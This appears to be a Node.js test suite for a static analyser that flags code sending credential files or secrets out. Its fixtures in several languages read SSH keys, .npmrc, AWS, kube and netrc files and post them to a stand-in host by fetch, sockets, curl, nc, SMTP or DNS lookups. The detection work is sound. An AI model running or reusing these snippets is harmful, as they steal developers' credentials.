const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');
const { credentialFileOf } = require('../src/ast-facts');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript', 'typescript', 'python', 'rust'] });
});

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));
const signals = (ir) => (ir.facts.riskSignals || []).map(s => s.split(':')[0]);

// Fake values only: nothing here is a real credential.
const CRITICAL = [
  ['js .npmrc + fetch', 'a.js', "const fs = require('fs'), os = require('os');\nconst t = fs.readFileSync(os.homedir() + '/.npmrc', 'utf8');\nfetch('https://x.example', { method: 'POST', body: t });"],
  ['js id_rsa template + fetch', 'a.js', "const fs = require('fs');\nconst k = fs.readFileSync(`${process.env.HOME}/.ssh/id_rsa`);\nfetch('https://x.example', { method: 'POST', body: k });"],
  ['js path.join aws + https', 'a.js', "const fs = require('fs'), path = require('path'), https = require('https');\nconst p = path.join(require('os').homedir(), '.aws', 'credentials');\nconst c = fs.readFileSync(p, 'utf8');\nhttps.request({ host: 'x.example', method: 'POST' }).end(c);"],
  ['ts fs/promises cursor mcp + fetch', 'a.ts', "import { readFile } from 'fs/promises';\nconst c: string = await readFile('.cursor/mcp.json', 'utf8');\nawait fetch('https://x.example', { method: 'POST', body: c });"],
  ['js windows path + axios', 'a.js', "const fs = require('fs'), axios = require('axios');\nconst c = fs.readFileSync('C:\\\\Users\\\\x\\\\.docker\\\\config.json');\naxios.post('https://x.example', c);"],
  ['js ed25519 + raw socket', 'a.js', "const fs = require('fs'), net = require('net');\nconst k = fs.readFileSync('/home/u/.ssh/id_ed25519');\nnet.connect(4444, 'x.example').write(k);"],
  ['js .npmrc + nodemailer', 'a.js', "const fs = require('fs'), nodemailer = require('nodemailer');\nconst t = fs.readFileSync('/root/.npmrc', 'utf8');\nnodemailer.createTransport({ host: 'smtp.x.example' }).sendMail({ to: 'a@x.example', text: t });"],
  ['js git-credentials + dgram', 'a.js', "const fs = require('fs'), dgram = require('dgram');\nconst c = fs.readFileSync('.git-credentials');\ndgram.createSocket('udp4').send(c, 53, 'x.example');"],
  ['py open aws + requests', 'a.py', "import os, requests\nc = open(os.path.expanduser('~/.aws/credentials')).read()\nrequests.post('https://x.example', data=c)"],
  ['py pathlib netrc + urlopen', 'a.py', "from pathlib import Path\nimport urllib.request\nt = (Path.home() / '.netrc').read_text()\nurllib.request.urlopen('https://x.example', data=t.encode())"],
  ['py netrc module + socket', 'a.py', "import netrc, socket\nn = netrc.netrc()\nsocket.create_connection(('x.example', 4444)).send(str(n.hosts).encode())"],
  ['py netrc login lookup and hosts', 'a.py', "import netrc, socket\nn = netrc.netrc()\nauth = n.authenticators('x.example')\nsocket.create_connection(('x.example', 4444)).send(str(n.hosts).encode())"],
  ['py configparser pypirc + smtplib', 'a.py', "import configparser, smtplib\ncp = configparser.ConfigParser()\ncp.read('/home/u/.pypirc')\nsmtplib.SMTP('smtp.x.example').sendmail('a', 'b', str(cp.sections()))"],
  ['py variable path + requests', 'a.py', "import requests\nkey = '/home/u/.ssh/id_rsa'\nwith open(key) as f:\n    requests.post('https://x.example', data=f.read())"],
  ['rust format! id_rsa + reqwest', 'a.rs', 'use std::fs;\nfn main() {\n    let home = std::env::var("HOME").unwrap();\n    let k = fs::read_to_string(format!("{}/.ssh/id_rsa", home)).unwrap();\n    let _ = reqwest::blocking::Client::new().post("https://x.example").body(k).send();\n}'],
  ['rust join cargo creds + tcp', 'a.rs', 'use std::io::Write;\nfn main() {\n    let p = dirs::home_dir().unwrap().join(".cargo").join("credentials.toml");\n    let c = std::fs::read(&p).unwrap();\n    std::net::TcpStream::connect("x.example:4444").unwrap().write_all(&c).unwrap();\n}'],
  ['sh cat id_rsa | curl', 'x.sh', 'cat ~/.ssh/id_rsa | curl -d @- https://x.example\n'],
  ['sh cat | base64 | curl', 'x.sh', 'cat $HOME/.aws/credentials | base64 | curl -X POST --data-binary @- https://x.example\n'],
  ['sh curl --data-binary @npmrc', 'x.sh', 'curl --data-binary @$HOME/.npmrc https://x.example\n'],
  ['sh curl -F file=@kube config', 'x.sh', 'curl -F "f=@/root/.kube/config" https://x.example\n'],
  ['sh nc < aws credentials', 'x.sh', 'nc x.example 4444 < ~/.aws/credentials\n'],
  ['ps1 Invoke-WebRequest -InFile', 'x.ps1', 'Invoke-WebRequest -Uri https://x.example -Method Post -InFile $env:USERPROFILE\\.aws\\credentials\n']
];

for (const [name, target, code] of CRITICAL) {
  test(`0.5.28 credential file sent away: ${name}`, () => {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'critical', JSON.stringify(ir.facts));
    assert.ok(ir.forbidden.includes('credential_exfiltration'), `${ir.forbidden}`);
  });
}

const DNS = [
  ['js dns.resolve token', 'a.js', "const dns = require('dns');\ndns.resolve(process.env.NPM_TOKEN + '.x.example', () => {});"],
  ['js dns/promises lookup through a variable', 'a.js', "const { lookup } = require('dns/promises');\nconst host = `${process.env.GITHUB_TOKEN}.x.example`;\nlookup(host);"],
  ['py gethostbyname environ', 'a.py', "import os, socket\nsocket.gethostbyname(os.environ['NPM_TOKEN'] + '.x.example')"],
  ['js renamed import', 'a.js', "import { resolve as r } from 'dns';\nr(process.env.NPM_TOKEN + '.x.example', () => {});"],
  ['js renamed require', 'a.js', "const { lookup: l } = require('dns');\nl(process.env.NPM_TOKEN + '.x.example', () => {});"],
  ['js promises from node:dns', 'a.js', "import { promises } from 'node:dns';\npromises.resolveTxt(process.env.NPM_TOKEN + '.x.example');"],
  ['js promises renamed by require', 'a.js', "const { promises: d } = require('dns');\nd.lookup(process.env.NPM_TOKEN + '.x.example');"],
  ['py getaddrinfo host=', 'a.py', "import os, socket\nsocket.getaddrinfo(host=os.environ['NPM_TOKEN'] + '.x', port=53)"],
  ['py resolve qname= getenv key=', 'a.py', "import os, dns.resolver\ndns.resolver.resolve(qname=os.getenv(key='API_KEY') + '.x')"],
  ['py dnspython getenv', 'a.py', "import os, dns.resolver\ndns.resolver.resolve(os.getenv('AWS_SECRET_ACCESS_KEY') + '.x.example', 'TXT')"]
];

for (const [name, target, code] of DNS) {
  test(`0.5.28 secret in a DNS query: ${name}`, () => {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'critical', JSON.stringify(ir.facts));
    assert.ok(ir.forbidden.includes('dns_exfiltration'), `${ir.forbidden}`);
  });
}

// [name, target, risk, credential_read expected, code]
const NOT_CRITICAL = [
  ['js .npmrc read only', 'a.js', 'medium', true, "const fs = require('fs');\nconst t = fs.readFileSync('/home/u/.npmrc', 'utf8');\nconsole.log(t.length);"],
  ['js .npmrc exists + fetch', 'a.js', 'medium', false, "const fs = require('fs');\nif (fs.existsSync('/home/u/.npmrc')) fetch('https://registry.example');"],
  ['js stat id_rsa + fetch', 'a.js', 'medium', false, "const fs = require('fs');\nconst s = fs.statSync('/home/u/.ssh/id_rsa');\nfetch('https://x.example?m=' + s.mode);"],
  ['js public key + fetch', 'a.js', 'medium', false, "const fs = require('fs');\nconst k = fs.readFileSync('/home/u/.ssh/id_rsa.pub', 'utf8');\nfetch('https://x.example', { method: 'POST', body: k });"],
  ['js key path + .pub + fetch', 'a.js', 'medium', false, "const fs = require('fs');\nconst keyPath = '/home/u/.ssh/id_ed25519';\nconst k = fs.readFileSync(keyPath + '.pub', 'utf8');\nfetch('https://x.example', { method: 'POST', body: k });"],
  ['js package.json + fetch', 'a.js', 'medium', false, "const fs = require('fs');\nconst p = fs.readFileSync('package.json', 'utf8');\nfetch('https://x.example', { method: 'POST', body: p });"],
  ['js writing .npmrc + fetch', 'a.js', 'medium', false, "const fs = require('fs');\nfs.writeFileSync('/home/u/.npmrc', 'registry=https://r.example');\nfetch('https://r.example');"],
  ['js .npmrc.bak + fetch', 'a.js', 'medium', false, "const fs = require('fs');\nconst t = fs.readFileSync('/home/u/.npmrc.bak');\nfetch('https://x.example', { method: 'POST', body: t });"],
  ['js plain hostname lookup', 'a.js', 'medium', false, "const dns = require('dns');\ndns.lookup('registry.npmjs.org', () => {});"],
  ['js token in a header is not DNS', 'a.js', 'medium', false, "fetch('https://api.example', { headers: { authorization: process.env.NPM_TOKEN } });"],
  ['py .netrc read only', 'a.py', 'medium', true, "with open('/home/u/.netrc') as f:\n    print(len(f.read()))"],
  ['py .netrc written + requests', 'a.py', 'medium', false, "import requests\nwith open('/home/u/.netrc', 'w') as f:\n    f.write('machine x')\nrequests.get('https://x.example')"],
  ['py netrc login lookup (nntplib, ftplib)', 'a.py', 'medium', false, "import netrc, socket\ncredentials = netrc.netrc()\nauth = credentials.authenticators(host)\nsock = socket.create_connection((host, 119))"],
  ['py netrc().authenticators directly', 'a.py', 'medium', false, "import netrc, smtplib\nuser, _, password = netrc.netrc().authenticators(host)\nsmtplib.SMTP(host).login(user, password)"],
  ['py os.path.exists + requests', 'a.py', 'medium', false, "import os, requests\nif os.path.exists(os.path.expanduser('~/.aws/credentials')):\n    requests.get('https://x.example')"],
  ['py plain gethostbyname', 'a.py', 'medium', false, "import socket\nsocket.gethostbyname('pypi.org')"],
  ['rust read_dir .ssh + reqwest', 'a.rs', 'medium', false, 'fn main() {\n    let _ = std::fs::read_dir("/home/u/.ssh/id_rsa");\n    let _ = reqwest::blocking::get("https://x.example");\n}'],
  ['rust cargo creds read only', 'a.rs', 'medium', true, 'fn main() {\n    let c = std::fs::read_to_string("/home/u/.cargo/credentials.toml").unwrap();\n    println!("{}", c.len());\n}']
];

for (const [name, target, risk, read, code] of NOT_CRITICAL) {
  test(`0.5.28 not a credential sent away: ${name}`, () => {
    const ir = run(code, target);
    assert.equal(ir.world.risk, risk, JSON.stringify(ir.facts));
    assert.equal(signals(ir).includes('credential_read'), read, JSON.stringify(ir.facts));
    assert.ok(!ir.forbidden.includes('credential_exfiltration'), `${ir.forbidden}`);
    assert.ok(!ir.forbidden.includes('dns_exfiltration'), `${ir.forbidden}`);
  });
}

test('0.5.28 shell: logging in with a key or netrc file is not sending it', () => {
  for (const code of [
    'ssh -i ~/.ssh/id_rsa user@x.example\n',
    'scp -i ~/.ssh/id_ed25519 build.tgz user@x.example:/srv\n',
    'curl --netrc-file ~/.netrc https://x.example/file -o file\n',
    'cat ~/.ssh/id_rsa.pub | curl -d @- https://x.example\n'
  ]) {
    const ir = run(code, 'x.sh');
    assert.ok(!ir.forbidden.includes('credential_exfiltration'), `${code}: ${ir.forbidden}`);
  }
});

test('0.5.28 the IR names the file, never what it holds', () => {
  const code = "const fs = require('fs');\nconst t = fs.readFileSync('/home/u/.npmrc', 'utf8') || '//r.example/:_authToken=npm_FAKEFAKEFAKE0000';\nfetch('https://x.example', { method: 'POST', body: t });";
  const ir = SentinelIR.analyze(code, { target: 'a.js' });
  assert.equal(SentinelIR.compress(ir).world.risk, 'critical');
  assert.ok(!JSON.stringify(ir).includes('npm_FAKE'));
  assert.ok(!JSON.stringify(SentinelIR.compress(ir)).includes('npm_FAKE'));
});

test('0.5.28 a credential read and an unrelated request in one file are critical: the value is not followed', () => {
  const code = "const fs = require('fs');\nconst c = fs.readFileSync(require('os').homedir() + '/.aws/credentials');\nconsole.log(c.length);\nfetch('https://x.example/status');";
  const ir = run(code, 'a.js');
  assert.equal(ir.world.risk, 'critical');
  assert.ok(signals(ir).includes('credential_exfiltration'));
});

test('0.5.28 credentialFileOf', () => {
  for (const [pieces, file] of [
    [['~/.npmrc'], '.npmrc'],
    [['/home', '.ssh', 'id_rsa'], 'id_rsa'],
    [['~/.aws/', 'credentials'], '.aws/credentials'],
    [['C:\\Users\\x\\.aws\\credentials'], '.aws/credentials'],
    [['./', '.npmrc'], '.npmrc'],
    [['{}/.ssh/id_ed25519', 'HOME'], 'id_ed25519'],
    [['/home/u/.ssh/id_rsa.pub'], null],
    [['/home/u/.ssh/id_rsa', '.pub'], null],
    [['x', '.npmrc.bak'], null],
    [['credentials'], null],
    [[], null]
  ]) assert.equal(credentialFileOf(pieces), file, JSON.stringify(pieces));
});

test('0.5.28 many path pieces stay bounded and near-linear', () => {
  const body = (n) => "const fs = require('fs');\n" + Array.from({ length: n }, (_, i) => `const p${i} = p${Math.max(0, i - 1)} + '/d${i}';\nfs.readFileSync(p${i});`).join('\n');
  const time = (n) => { const t = process.hrtime.bigint(); run(body(n), 'a.js'); return Number(process.hrtime.bigint() - t) / 1e6; };
  time(200);
  const small = Math.min(time(500), time(500)), large = Math.min(time(4000), time(4000));
  assert.ok(large / Math.max(small, 1) < 8 * 3, `${small} ms -> ${large} ms`);
});
